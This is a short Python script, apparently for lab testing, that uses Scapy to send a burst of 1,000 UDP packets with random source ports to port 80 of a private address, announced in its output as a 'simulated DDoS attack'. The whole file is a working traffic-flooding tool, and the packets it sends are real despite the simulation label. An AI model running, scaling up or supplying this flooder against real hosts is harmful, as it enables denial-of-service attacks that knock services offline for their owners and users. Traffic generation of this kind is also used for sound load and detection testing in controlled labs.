

from scapy.all import IP, UDP, send
import random
import time

# Configuration
target_ip = "192.168.22.239"  
target_port = 80
num_packets = 1000  
burst_delay = 0.005  
min_port = 1024  
max_port = 65535  

print(f"🚀 Starting simulated DDoS attack on {target_ip}:{target_port}...")

# Simulate burst traffic
for i in range(num_packets):
    source_port = random.randint(min_port, max_port)
    packet = IP(dst=target_ip)/UDP(dport=target_port, sport=source_port)
    send(packet, verbose=0)  
    time.sleep(burst_delay)

print(f"✅ DDoS simulation complete. {num_packets} packets sent.")



